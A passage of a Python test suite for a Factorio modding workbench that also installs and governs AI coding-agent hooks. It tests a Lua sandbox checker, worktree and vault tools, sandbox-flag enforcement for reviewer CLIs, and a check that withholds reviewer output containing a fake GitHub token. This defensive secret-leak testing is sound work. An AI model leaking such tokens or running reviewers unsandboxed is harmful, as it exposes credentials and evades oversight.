            "local long_str = [[os.clock() inside long string]]",
            "local function on_tick()",
            "  global.count = (global.count or 0) + 1",
            "  local r = math.random()",
            "  return r",
            "end",
            "",
        ]),
        encoding="utf-8",
    )
    r_chk = subprocess.run([str(frun), "lua-check", str(mod_dir)], env=env, capture_output=True, text=True)
    assert r_chk.returncode == 0, r_chk.stdout + r_chk.stderr
    assert "2.x-storage" in r_chk.stdout
    assert "sandbox" not in r_chk.stdout
    assert "comment mentioning" not in r_chk.stdout

    # Bare `global` (1.x init idiom, pairs(global)) is flagged; fields and table keys are not
    fr_chk = _load_script("factorio_run_chk", REPO / "bin" / "factorio-run")
    for code in ("global = global or {}", "if not global then", "for k, v in pairs(global) do", "local g = global"):
        assert fr_chk._uses_global(code), code
    for code in ("local t = { global = true }", "x.global = 1", "obj:global()", "local globals = 1", "t = {a=1, global = 2}"):
        assert not fr_chk._uses_global(code), code

    # Sandbox-forbidden os.time / math.randomseed must fail with exit 1
    (mod_dir / "bad.lua").write_text("local t = os.time()" + NL + "math.randomseed(1)" + NL, encoding="utf-8")
    r_bad = subprocess.run([str(frun), "lua-check", str(mod_dir / "bad.lua")], env=env, capture_output=True, text=True)
    assert r_bad.returncode == 1
    assert "ERROR [sandbox]" in r_bad.stdout

    # Test filter_lines preserves Lua stack tracebacks after Error line
    fr_mod = _load_script("factorio_run_mod", REPO / "bin" / "factorio-run")
    sample_log = [
        "   0.123 Info ModManager.cpp:100: Loading mod foo",
        "   1.234 Error MainLoop.cpp:1429: Exception at tick 12: The mod First Bloom caused a non-recoverable error.",
        "Error while running event first-bloom::on_tick (ID 0)",
        "__first-bloom__/control.lua:42: attempt to index field 'reef' (a nil value)",
        "stack traceback:",
        "    __first-bloom__/control.lua:42: in function 'tick_reef'",
        "    __first-bloom__/control.lua:88: in function <__first-bloom__/control.lua:80>",
        "   1.500 Info ServerMultiplayerManager.cpp:900: Goodbye",
    ]
    kept = fr_mod.filter_lines(sample_log, fr_mod.KEEP_FACTORIO, fr_mod.ERROR_START_FACTORIO, is_factorio=True)
    joined = NL.join(kept)
    assert "__first-bloom__/control.lua:42" in joined
    assert "tick_reef" in joined
    assert "Loading mod foo" not in joined
    assert "Goodbye" not in joined

    # Test timeout kills hung process cleanly
    fake_fac = tmp_path / ".local" / "bin" / "factorio"
    fake_fac.write_text("#!/bin/sh" + NL + "sleep 30" + NL, encoding="utf-8")
    fake_fac.chmod(fake_fac.stat().st_mode | stat.S_IXUSR)
    rt = subprocess.run(
        [str(frun), "factorio", "--timeout", "1"],
        env=dict(env, FACTORIO_BIN=str(fake_fac)),
        capture_output=True, text=True,
    )
    assert rt.returncode == 124
    assert "timeout=true" in rt.stdout


def test_wt_worktree_lifecycle_and_wb_status(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    wt = str(tmp_path / ".local" / "bin" / "wt")

    repo = tmp_path / "code" / "demo-mod"
    repo.mkdir(parents=True)
    subprocess.run(["git", "-C", str(repo), "init", "-q", "-b", "main"], check=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.email", "t@example.com"], check=True)
    subprocess.run(["git", "-C", str(repo), "config", "user.name", "T"], check=True)
    (repo / "README.md").write_text("hi" + NL, encoding="utf-8")
    subprocess.run(["git", "-C", str(repo), "add", "README.md"], check=True)
    subprocess.run(["git", "-C", str(repo), "commit", "-q", "-m", "init"], check=True)

    c = subprocess.run([wt, "create", str(repo), "add-forge"], env=env, capture_output=True, text=True)
    assert c.returncode == 0, c.stderr
    wt_dir = Path(c.stdout.strip())
    assert wt_dir.is_dir()

    p = subprocess.run([wt, "path", "add-forge"], env=env, capture_output=True, text=True)
    assert p.stdout.strip() == str(wt_dir)

    (wt_dir / "dirty.txt").write_text("wip" + NL, encoding="utf-8")
    subprocess.run([wt, "set", "add-forge", "--comment", "tests green"], env=env, check=True, capture_output=True)
    ls = subprocess.run([wt, "list"], env=env, capture_output=True, text=True)
    assert "tests green" in ls.stdout and "1 dirty" in ls.stdout

    # wb-status runs cleanly and shows worktree + vault
    st = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert st.returncode == 0, st.stderr
    assert "add-forge" in st.stdout
    assert "## Vault" in st.stdout

    rm = subprocess.run([wt, "rm", "add-forge", "--force", "-d"], env=env, capture_output=True, text=True)
    assert rm.returncode == 0, rm.stderr
    assert not wt_dir.exists()


def test_daily_log_stop_hook(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    hook = str(tmp_path / ".local" / "share" / "factorio-workbench" / "hooks" / "daily-log-stop.sh")

    t_triv = tmp_path / "triv.jsonl"
    t_triv.write_text(json.dumps({"message": {"content": [{"type": "tool_use", "name": "Read", "input": {}}]}}) + NL)
    r0 = subprocess.run(
        [hook],
        input=json.dumps({"session_id": "d1", "transcript_path": str(t_triv)}),
        env=env, capture_output=True, text=True,
    )
    assert r0.returncode == 0 and r0.stdout == ""

    t_real = tmp_path / "real.jsonl"
    t_real.write_text(json.dumps({"message": {"content": [{"type": "tool_use", "name": "Edit", "input": {}}]}}) + NL)
    r1 = subprocess.run(
        [hook],
        input=json.dumps({"session_id": "d1", "transcript_path": str(t_real)}),
        env=env, capture_output=True, text=True,
    )
    assert r1.returncode == 0 and "vault-log" in json.loads(r1.stdout)["systemMessage"]
    r2 = subprocess.run(
        [hook],
        input=json.dumps({"session_id": "d1", "transcript_path": str(t_real)}),
        env=env, capture_output=True, text=True,
    )
    assert r2.stdout == ""


def test_blender_gpu_backend_order():
    sys.path.insert(0, str(REPO / "lib"))
    import blender_gpu

    assert blender_gpu.preferred_backends("Linux")[:2] == ("OPTIX", "CUDA")
    assert blender_gpu.preferred_backends("Darwin") == ("METAL",)
    assert (REPO / "bin" / "blender-gpu-check").is_file()


def test_lab_skills_and_shim(tmp_path: Path):
    lab = tmp_path / "code" / "factorio-agent-lab"
    (lab / "skills" / "headless-testing").mkdir(parents=True)
    (lab / "skills" / "headless-testing" / "SKILL.md").write_text("---\nname: headless-testing\n---\n", encoding="utf-8")
    (lab / "skills" / "factorio-2-1-dev").mkdir(parents=True)  # name clash: travel skill wins
    (lab / "skills" / "factorio-2-1-dev" / "SKILL.md").write_text("lab copy", encoding="utf-8")
    (lab / "workbench").mkdir()
    (lab / "workbench" / "lab.py").write_text("import sys; print('LAB', sys.argv[1:])", encoding="utf-8")
    env = _env(tmp_path)

    r = subprocess.run(
        [str(REPO / "install.sh"), "--harnesses", "antigravity,codex,claude"],
        env=env, capture_output=True, text=True,
    )
    assert r.returncode == 0, r.stdout + r.stderr
    for root in (".claude", ".agents"):
        linked = tmp_path / root / "skills" / "headless-testing"
        assert linked.is_symlink() and (linked / "SKILL.md").is_file()
        assert "lab copy" not in (tmp_path / root / "skills" / "factorio-2-1-dev" / "SKILL.md").read_text(encoding="utf-8")

    out = subprocess.run([str(tmp_path / ".local" / "bin" / "lab"), "test", "--all"], env=env, capture_output=True, text=True)
    assert out.returncode == 0 and "LAB ['test', '--all']" in out.stdout, out.stdout + out.stderr

    rc = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert "[OK  ] factorio-agent-lab" in rc.stdout, rc.stdout

    ru = subprocess.run([str(REPO / "install.sh"), "uninstall"], env=env, capture_output=True, text=True)
    assert ru.returncode == 0
    assert not (tmp_path / ".claude" / "skills" / "headless-testing").exists()
    assert (lab / "skills" / "headless-testing" / "SKILL.md").is_file(), "uninstall must not touch the lab checkout"


def test_bootstrap_apt_line_continues():
    text = (REPO / "bootstrap-ubuntu.sh").read_text(encoding="utf-8")
    assert "BASE_PKGS=(" in text and '"${APT[@]}" install -y -qq "${BASE_PKGS[@]}"' in text
    # Every apt-get call waits for the dpkg lock (unattended-upgrades on a fresh install)
    assert "DPkg::Lock::Timeout" in text
    for line in text.splitlines():
        if "apt-get" in line and not line.lstrip().startswith(("#", "echo")):
            assert "DPkg::Lock::Timeout" in line, line
    assert "factorio-agent-lab.git" in text
    assert "antigravity.google/cli/install.sh" in text
    # Re-running updates in place: agy update + codex@latest instead of skipping existing installs
    assert "agy update" in text
    assert "npm install -g @openai/codex@latest" in text
    assert "@anthropic-ai/claude-code" not in text
    # git identity is seeded from a signed-in gh before the warning
    assert text.index("gh auth status") < text.index('FAILED_STEPS+=("git-identity")')


def test_factorio_run_split_timeout_and_cross_review_gemini_fallback(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)

    fr_mod = _load_script("factorio_run_mod2", REPO / "bin" / "factorio-run")
    t1, rest1 = fr_mod._split_timeout(["-b", "-P", "sprite.py", "--", "--timeout", "10"], default_timeout=0)
    assert t1 == 0 and rest1 == ["-b", "-P", "sprite.py", "--", "--timeout", "10"]
    t2, rest2 = fr_mod._split_timeout(["--timeout", "60", "-b", "-P", "sprite.py", "--", "--timeout", "10"], default_timeout=0)
    assert t2 == 60 and rest2 == ["-b", "-P", "sprite.py", "--", "--timeout", "10"]

    # Stub gemini that rejects --approval-mode (old CLI): cross-review must refuse, never rerun without it.
    marker = tmp_path / "gemini-ran-unsandboxed"
    stub_g = tmp_path / ".local" / "bin" / "gemini"
    stub_g.write_text(
        NL.join([
            "#!/bin/sh",
            "case \"$*\" in",
            "  *--approval-mode*) echo \"Invalid values: approval-mode\" >&2; exit 1 ;;",
            "esac",
            f"touch {marker}",
            "cat >/dev/null",
            "echo \"Verdict: OK\"",
            "",
        ]),
        encoding="utf-8",
    )
    stub_g.chmod(stub_g.stat().st_mode | stat.S_IXUSR)
    sample = tmp_path / "doc.md"
    sample.write_text("# Doc" + NL + "Hello" + NL, encoding="utf-8")
    r = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "cross-review"), "--reviewer", "gemini", "--kind", "doc", "--goal", "test", "--file", str(sample)],
        env=env, capture_output=True, text=True,
    )
    assert r.returncode == 4, r.stderr
    assert "rejected a sandbox flag" in r.stderr
    assert not marker.exists()

    # Stub codex that rejects --ignore-user-config (clap's "unexpected argument"): must refuse, never rerun unsandboxed.
    _stub(tmp_path / ".local" / "bin" / "agy", AGY_STUB)
    c_marker = tmp_path / "codex-ran-unsandboxed"
    stub_x = tmp_path / ".local" / "bin" / "codex"
    stub_x.write_text(
        NL.join([
            "#!/bin/sh",
            'case "$*" in',
            '  *--ignore-user-config*) echo "error: unexpected argument \'--ignore-user-config\' found" >&2; exit 2 ;;',
            "esac",
            f"touch {c_marker}",
            "cat >/dev/null",
            'echo "Verdict: OK"',
            "",
        ]),
        encoding="utf-8",
    )
    stub_x.chmod(stub_x.stat().st_mode | stat.S_IXUSR)
    rx = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "cross-review"), "--kind", "doc", "--goal", "test", "--file", str(sample)],
        env=env, capture_output=True, text=True,
    )
    assert rx.returncode == 4, rx.stderr
    assert "rejected a sandbox flag" in rx.stderr and "@openai/codex" in rx.stderr
    assert not c_marker.exists()


def test_vault_sync_sets_upstream_on_first_push(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    vault = tmp_path / "vault"
    bare = tmp_path / "bare.git"
    subprocess.run(["git", "init", "-q", "--bare", str(bare)], check=True)
    subprocess.run(["git", "-C", str(vault), "init", "-q", "-b", "main"], check=True)
    subprocess.run(["git", "-C", str(vault), "config", "user.email", "t@example.com"], check=True)
    subprocess.run(["git", "-C", str(vault), "config", "user.name", "T"], check=True)
    subprocess.run(["git", "-C", str(vault), "remote", "add", "origin", str(bare)], check=True)
    r = subprocess.run([str(tmp_path / ".local" / "bin" / "vault-sync")], env=env, capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    assert "pushed" in r.stdout
    up = subprocess.run(["git", "-C", str(vault), "rev-parse", "--abbrev-ref", "@{u}"], capture_output=True, text=True)
    assert up.returncode == 0 and up.stdout.strip() == "origin/main"


def test_blender_gpu_explicit_cpu_and_glass_safe_bounces(monkeypatch):
    from types import SimpleNamespace

    sys.path.insert(0, str(REPO / "lib"))
    import blender_gpu

    dev_gpu = SimpleNamespace(type="OPTIX", name="RTX", use=False)
    dev_cpu = SimpleNamespace(type="CPU", name="CPU", use=True)
    prefs = SimpleNamespace(compute_device_type="", devices=[dev_gpu, dev_cpu], get_devices=lambda: None)
    fake_bpy = SimpleNamespace(
        context=SimpleNamespace(preferences=SimpleNamespace(addons={"cycles": SimpleNamespace(preferences=prefs)}))
    )
    monkeypatch.setitem(sys.modules, "bpy", fake_bpy)

    def make_scene():
        return SimpleNamespace(
            render=SimpleNamespace(engine="", film_transparent=False, use_persistent_data=False),
            cycles=SimpleNamespace(
                samples=0, use_adaptive_sampling=False, adaptive_threshold=0.0,
                use_denoising=False, denoising_input_passes="", device="", denoiser="",
                max_bounces=12, diffuse_bounces=4, glossy_bounces=4,
                transmission_bounces=12, transparent_max_bounces=8, volume_bounces=0,
            ),
        )

    sc_cpu = make_scene()
    assert blender_gpu.configure_cycles(sc_cpu, prefer=(), sprite_bounces=True) == "CPU"
    assert sc_cpu.cycles.device == "CPU" and dev_gpu.use is False
    assert sc_cpu.cycles.max_bounces == 8 and sc_cpu.cycles.transmission_bounces == 8
    assert sc_cpu.cycles.diffuse_bounces == 2 and sc_cpu.cycles.glossy_bounces == 2

    sc_gpu = make_scene()
    assert blender_gpu.configure_cycles(sc_gpu, prefer=("OPTIX",), sprite_bounces=True) == "OPTIX"
    assert sc_gpu.cycles.device == "GPU" and dev_gpu.use is True and dev_cpu.use is False


def test_factorio_run_read_data_resolves_headless_tarball(tmp_path: Path):
    fr_mod = _load_script("factorio_run_rd", REPO / "bin" / "factorio-run")
    root = tmp_path / "opt" / "factorio"
    exe = root / "bin" / "x64" / "factorio"
    data = root / "data"
    exe.parent.mkdir(parents=True)
    data.mkdir(parents=True)
    exe.write_text("#!/bin/sh" + chr(10), encoding="utf-8")
    # Empty unrelated data/ dir must NOT be mistaken for Factorio's read-data
    assert fr_mod._factorio_read_data(str(exe)) == "__PATH__system-read-data__"
    (data / "base").mkdir()
    (data / "core").mkdir()
    (data / "base" / "info.json").write_text('{"name":"base"}', encoding="utf-8")
    assert fr_mod._factorio_read_data(str(exe)) == str(data.resolve())
    assert fr_mod._factorio_read_data(None) == "__PATH__system-read-data__"


def test_orca_check_rejects_gnome_screen_reader_and_accepts_orca_ide(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)

    # Stub GNOME screen reader as `orca` in PATH
    fake_bin = tmp_path / "fakebin"
    fake_bin.mkdir()
    orca_bin = fake_bin / "orca"
    orca_bin.write_text("#!/bin/sh\necho 'Usage: orca [OPTION...] GNOME screen reader'\n", encoding="utf-8")
    orca_bin.chmod(0o755)
    # Mask any fallback CLI inherited from the host.
    (fake_bin / "orca-ide").symlink_to(orca_bin)
    env["PATH"] = f"{fake_bin}:{env['PATH']}"

    rc = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert "[WARN] orca" in rc.stdout and "screen reader" in rc.stdout, rc.stdout
    ws = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert "orca:-" in ws.stdout, ws.stdout

    # Replace with stub Orca IDE CLI (`--help` lists `worktree`)
    checkout = tmp_path / "detached"
    checkout.mkdir()
    (checkout / ".git").touch()
    response = json.dumps({"result": {"worktrees": [
        {"hostId": "local", "path": str(checkout) + "/", "branch": None}
    ]}})
    orca_bin.write_text("#!/bin/sh\nif [ \"$1\" = --help ]; then echo 'worktree list'; "
                        f"else echo '{response}'; fi\n", encoding="utf-8")
    rc2 = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert "[OK  ] orca" in rc2.stdout, rc2.stdout
    ws2 = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert "orca:ok" in ws2.stdout, ws2.stdout
    assert "Orca detached" in ws2.stdout

def test_voice_profile_config_recall_and_preservation(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)

    vp = tmp_path / "vault" / "Projects" / "Voice Profile.md"
    assert vp.is_file()

    # wbconf get voice_profile resolves to <vault_dir>/Projects/Voice Profile.md
    r_cfg = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "wbconf"), "get", "voice_profile"],
        env=env, capture_output=True, text=True,
    )
    assert r_cfg.returncode == 0, r_cfg.stderr
    assert Path(r_cfg.stdout.strip()) == vp

    # User edits to Voice Profile.md survive re-install
    custom = "# Voice Profile" + NL + NL + "Last refreshed: 2026-12-16 manual seed" + NL + NL + "Unique token: xylophone_voice_marker" + NL
    vp.write_text(custom, encoding="utf-8")
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    assert vp.read_text(encoding="utf-8") == custom

    # vault-recall skips Voice Profile on indirect token queries, returns it when named directly
    vr = str(tmp_path / ".local" / "bin" / "vault-recall")
    r_skip = subprocess.run([vr, "xylophone_voice_marker"], env=env, capture_output=True, text=True)
    assert r_skip.returncode == 0
    assert "Projects/Voice Profile.md" not in r_skip.stdout
    r_exact = subprocess.run([vr, "Voice Profile"], env=env, capture_output=True, text=True)
    assert r_exact.returncode == 0
    assert "Projects/Voice Profile.md" in r_exact.stdout

    # wb-status reports voice status and does not count Voice Profile as a project page
    st = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert st.returncode == 0, st.stderr
    assert "0 projects" in st.stdout
    assert "voice    : present (2026-12-16 manual seed)" in st.stdout

    # VAULT_DIR override stays consistent between wbconf get voice_profile and wb-status
    alt_vault = tmp_path / "alt-vault"
    (alt_vault / "Projects").mkdir(parents=True)
    alt_vp = alt_vault / "Projects" / "Voice Profile.md"
    alt_vp.write_text("# Voice Profile" + NL + "Last refreshed: 2026-12-17 alt vault" + NL, encoding="utf-8")
    env_alt = dict(env, VAULT_DIR=str(alt_vault))
    r_alt_cfg = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "wbconf"), "get", "voice_profile"],
        env=env_alt, capture_output=True, text=True,
    )
    assert Path(r_alt_cfg.stdout.strip()) == alt_vp
    st_alt = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env_alt, capture_output=True, text=True)
    assert "voice    : present (2026-12-17 alt vault)" in st_alt.stdout

    # Custom configured voice_profile path is seeded by install.sh and reported by wb-status
    custom_vp = tmp_path / "nested" / "dir" / "custom-voice.md"
    cfg_path = tmp_path / ".config" / "factorio-workbench" / "config.json"
    cfg_data = json.loads(cfg_path.read_text(encoding="utf-8"))
    cfg_data["voice_profile"] = str(custom_vp)
    cfg_path.write_text(json.dumps(cfg_data, indent=2) + NL, encoding="utf-8")
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    assert custom_vp.is_file()
    r_cust = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "wbconf"), "get", "voice_profile"],
        env=env, capture_output=True, text=True,
    )
    assert Path(r_cust.stdout.strip()) == custom_vp
    st_cust = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert "voice    : present (never" in st_cust.stdout


def test_vault_sync_fails_loudly_on_rejected_push_but_not_offline(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    vault = tmp_path / "vault"
    bare = tmp_path / "bare.git"
    subprocess.run(["git", "init", "-q", "--bare", str(bare)], check=True)
    hook = bare / "hooks" / "pre-receive"
    hook.write_text("#!/bin/sh" + NL + "echo 'denied by policy' >&2" + NL + "exit 1" + NL, encoding="utf-8")
    hook.chmod(0o755)
    subprocess.run(["git", "-C", str(vault), "init", "-q", "-b", "main"], check=True)
    subprocess.run(["git", "-C", str(vault), "config", "user.email", "t@example.com"], check=True)
    subprocess.run(["git", "-C", str(vault), "config", "user.name", "T"], check=True)
    subprocess.run(["git", "-C", str(vault), "remote", "add", "origin", str(bare)], check=True)
    r = subprocess.run([str(tmp_path / ".local" / "bin" / "vault-sync")], env=env, capture_output=True, text=True)
    assert r.returncode == 1, r.stdout
    assert "failed" in r.stderr and "denied by policy" in r.stderr

    vs_mod = _load_script("vault_sync_mod", REPO / "bin" / "vault-sync")
    assert vs_mod._looks_offline(128, "ssh: Could not resolve hostname github.com: nodename nor servname")
    assert vs_mod._looks_offline(124, "timed out after 20s")
    assert not vs_mod._looks_offline(128, "remote: Permission to x/y.git denied to z. fatal: unable to access")
    assert not vs_mod._looks_offline(1, "! [rejected] main -> main (non-fast-forward)")


def test_vault_seed_ships_gitignore_and_respects_skip(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    gi = tmp_path / "vault" / ".gitignore"
    assert gi.is_file() and ".obsidian/workspace.json" in gi.read_text(encoding="utf-8")

    env2 = _env(tmp_path / "h2")
    env2["WB_SKIP_VAULT_SEED"] = "1"
    subprocess.run([str(REPO / "install.sh")], env=env2, check=True, capture_output=True)
    assert not (tmp_path / "h2" / "vault").exists()


def test_codex_hooks_adapter_and_rollout_stop_hook(tmp_path: Path):
    env = _env(tmp_path)
    subprocess.run([str(REPO / "install.sh")], env=env, check=True, capture_output=True)
    hooks = tmp_path / ".local" / "share" / "factorio-workbench" / "hooks"
    c_env = dict(env, WB_HOOK_ADAPTER="codex")

    # memory-inject on UserPromptSubmit under the Codex adapter
    mem_dir = tmp_path / "mem"
    mem_dir.mkdir()
    c_env["FACTORIO_WB_MEMORY_DIR"] = str(mem_dir)
    (mem_dir / "feedback_codex.md").write_text(
        NL.join([
            "---",
            "name: Codex factorio tip",
            "description: Always run lua-check first",
            "type: feedback",
            "scope: global",
            "metadata:",
            r'  triggers: "factorio\s+--test"',
            "---",
            "Run factorio-run lua-check before factorio --test.",
            "",
        ]),
        encoding="utf-8",
    )
    r_mem = subprocess.run(
        [str(hooks / "memory-inject.py")],
        input=json.dumps({
            "hook_event_name": "UserPromptSubmit",
            "session_id": "cs1",
            "prompt": "factorio --test-scenario mod/s1",
        }),
        env=c_env, capture_output=True, text=True,
    )
    assert r_mem.returncode == 0
    out_mem = json.loads(r_mem.stdout)
    assert out_mem["hookSpecificOutput"]["hookEventName"] == "UserPromptSubmit"
    assert "lua-check" in out_mem["hookSpecificOutput"]["additionalContext"]

    # wait-guard denies foreground sleep >= 20s using Codex PreToolUse schema
    r_wg = subprocess.run(
        [str(hooks / "wait-guard.sh")],
        input=json.dumps({"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {"command": "sleep 30"}}),
        env=c_env, capture_output=True, text=True,
    )
    assert r_wg.returncode == 0
    assert json.loads(r_wg.stdout)["hookSpecificOutput"]["permissionDecision"] == "deny"

    # Issue creation remains available before and after a review.
    r_rg1 = subprocess.run(
        [str(hooks / "review-gate.sh")],
        input=json.dumps({
            "hook_event_name": "PreToolUse",
            "session_id": "codex-sess-1",
            "tool_name": "Bash",
            "tool_input": {"command": "gh issue create --title x"},
        }),
        env=c_env, capture_output=True, text=True,
    )
    assert r_rg1.returncode == 0 and r_rg1.stdout == ""

    _stub(tmp_path / ".local" / "bin" / "agy", AGY_STUB)
    agy_log = tmp_path / "agy-args.json"
    doc = tmp_path / "plan.md"
    doc.write_text("# Plan" + NL + "Ship feature." + NL, encoding="utf-8")
    # When both CODEX_SESSION_ID and CODEX_THREAD_ID are set and differ, markers are written for BOTH
    # so Codex hooks (which send ThreadId as session_id) unblock cleanly.
    r_cr = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "cross-review"), "--kind", "plan", "--goal", "ship", "--file", str(doc)],
        env=dict(env, CODEX_SESSION_ID="codex-sess-other", CODEX_THREAD_ID="codex-sess-1", AGY_STUB_LOG=str(agy_log)),
        capture_output=True, text=True,
    )
    assert r_cr.returncode == 0 and "reviewer=antigravity" in r_cr.stdout, r_cr.stderr
    assert r_cr.stdout.startswith("Verdict: OK"), r_cr.stdout
    agy_args = json.loads(agy_log.read_text(encoding="utf-8"))
    for flag in ("--input-format", "--output-format", "--mode", "--sandbox", "--disable-slash-commands", "--settings"):
        assert flag in agy_args, agy_args
    assert agy_args[agy_args.index("--mode") + 1] == "plan"
    assert json.loads(agy_args[agy_args.index("--settings") + 1])["toolPermission"] == "strict"
    # A non-SUCCESS agy result is reported as unavailable, never as a review
    r_cr_fail = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "cross-review"), "--kind", "plan", "--goal", "ship", "--file", str(doc),
         "--reviewer", "antigravity"],
        env=dict(env, AGY_STUB_STATUS="ERROR"), capture_output=True, text=True,
    )
    assert r_cr_fail.returncode == 4 and "quota" in r_cr_fail.stderr, r_cr_fail.stdout + r_cr_fail.stderr
    cr_state = tmp_path / ".local" / "share" / "factorio-workbench" / "state" / "cross-review"
    assert (cr_state / "codex-sess-1.json").is_file()
    assert (cr_state / "codex-sess-other.json").is_file()

    r_rg2 = subprocess.run(
        [str(hooks / "review-gate.sh")],
        input=json.dumps({
            "hook_event_name": "PreToolUse",
            "session_id": "codex-sess-1",
            "tool_name": "Bash",
            "tool_input": {"command": "gh issue create --title x"},
        }),
        env=c_env, capture_output=True, text=True,
    )
    assert r_rg2.returncode == 0 and r_rg2.stdout == ""

    # Reviewer output containing a secret is withheld (exit 3) and never saved
    stub_leak = tmp_path / ".local" / "bin" / "codex"
    stub_leak.write_text("#!/bin/sh" + NL + "cat >/dev/null" + NL + "echo 'leaked ghp_1234567890abcdefghijklmno'" + NL, encoding="utf-8")
    stub_leak.chmod(stub_leak.stat().st_mode | stat.S_IXUSR)
    r_leak = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "cross-review"), "--reviewer", "codex", "--kind", "plan", "--goal", "ship", "--file", str(doc)],
        env=env, capture_output=True, text=True,
    )
    assert r_leak.returncode == 3
    assert "ghp_" not in r_leak.stdout
    assert "ghp_" not in (cr_state / "last-review.md").read_text(encoding="utf-8")

    # Non-writable state dir makes write_marker warn cleanly without crashing
    ro_state = tmp_path / "ro-state"
    ro_state.write_text("not a dir", encoding="utf-8")
    r_ro = subprocess.run(
        [str(tmp_path / ".local" / "bin" / "cross-review"), "--reviewer", "antigravity", "--kind", "plan", "--goal", "ship", "--file", str(doc)],
        env=dict(env, FACTORIO_WB_STATE=str(ro_state)), capture_output=True, text=True,
    )
    assert r_ro.returncode == 0 and "Verdict: OK" in r_ro.stdout
    assert "could not write review marker" in r_ro.stderr

    # Codex adapter must fail closed on "ask" via deny + confirm prompt (never unsupported permissionDecision="ask")
    sys.path.insert(0, str(REPO / "lib"))
    from adapters import codex as codex_adapter
    ev_ask = codex_adapter.hook_event({"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {"command": "x"}}, "pre_tool")
    out_ask, err_ask, rc_ask = codex_adapter.hook_output(ev_ask, {"decision": "ask", "reason": "check first"})
    parsed_ask = json.loads(out_ask)
    assert rc_ask == 0 and err_ask == ""
    assert parsed_ask["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert "Confirm with the user" in parsed_ask["hookSpecificOutput"]["permissionDecisionReason"]

    # daily-log-stop.sh understands Codex rollout JSONL transcripts
    stop_hook = str(hooks / "daily-log-stop.sh")
    t_codex_triv = tmp_path / "codex-triv.jsonl"
    t_codex_triv.write_text(
        json.dumps({"type": "response_item", "payload": {"type": "function_call", "name": "exec_command", "arguments": '{"cmd":"ls"}'}}) + NL,
        encoding="utf-8",
    )
    rs0 = subprocess.run(
        [stop_hook],
        input=json.dumps({"hook_event_name": "Stop", "session_id": "cdx1", "transcript_path": str(t_codex_triv)}),
        env=env, capture_output=True, text=True,
    )
    assert rs0.returncode == 0 and rs0.stdout == ""

    t_codex_write = tmp_path / "codex-write.jsonl"
    t_codex_write.write_text(
        json.dumps({"type": "response_item", "payload": {"type": "custom_tool_call", "name": "apply_patch", "input": "*** Begin Patch"}}) + NL,
        encoding="utf-8",
    )
    rs1 = subprocess.run(
        [stop_hook],
        input=json.dumps({"hook_event_name": "Stop", "session_id": "cdx1", "transcript_path": str(t_codex_write)}),
        env=env, capture_output=True, text=True,
    )
    assert rs1.returncode == 0 and "vault-log" in json.loads(rs1.stdout)["systemMessage"]

    # Headless env skips stop nudge
    rs_hl = subprocess.run(
        [stop_hook],
        input=json.dumps({"hook_event_name": "Stop", "session_id": "cdx2", "transcript_path": str(t_codex_write)}),
        env=dict(env, CODEX_DISABLE_AUTO_MEMORY="1"), capture_output=True, text=True,
    )
    assert rs_hl.returncode == 0 and rs_hl.stdout == ""

    # wb-status lists codex CLI
    st = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert st.returncode == 0 and "codex:" in st.stdout

    # Clean uninstall removes hooks.json entirely when it has no user hooks
    ru = subprocess.run([str(REPO / "install.sh"), "uninstall"], env=env, capture_output=True, text=True)
    assert ru.returncode == 0
    assert not (tmp_path / ".codex" / "hooks.json").exists()


def test_optional_gemini_harness_still_supported(tmp_path: Path):
    env = _env(tmp_path)
    cfg_dir = tmp_path / ".config" / "factorio-workbench"
    cfg_dir.mkdir(parents=True)
    iso_gemini = tmp_path / "iso-gemini"
    (iso_gemini / ".gemini").mkdir(parents=True)
    (iso_gemini / ".gemini" / "GEMINI.md").write_text("# Gemini user notes" + NL, encoding="utf-8")
    (cfg_dir / "config.json").write_text(
        json.dumps({"gemini_home": str(iso_gemini)}),
        encoding="utf-8",
    )

    r = subprocess.run([str(REPO / "install.sh"), "--harnesses", "claude,gemini"], env=env, capture_output=True, text=True)
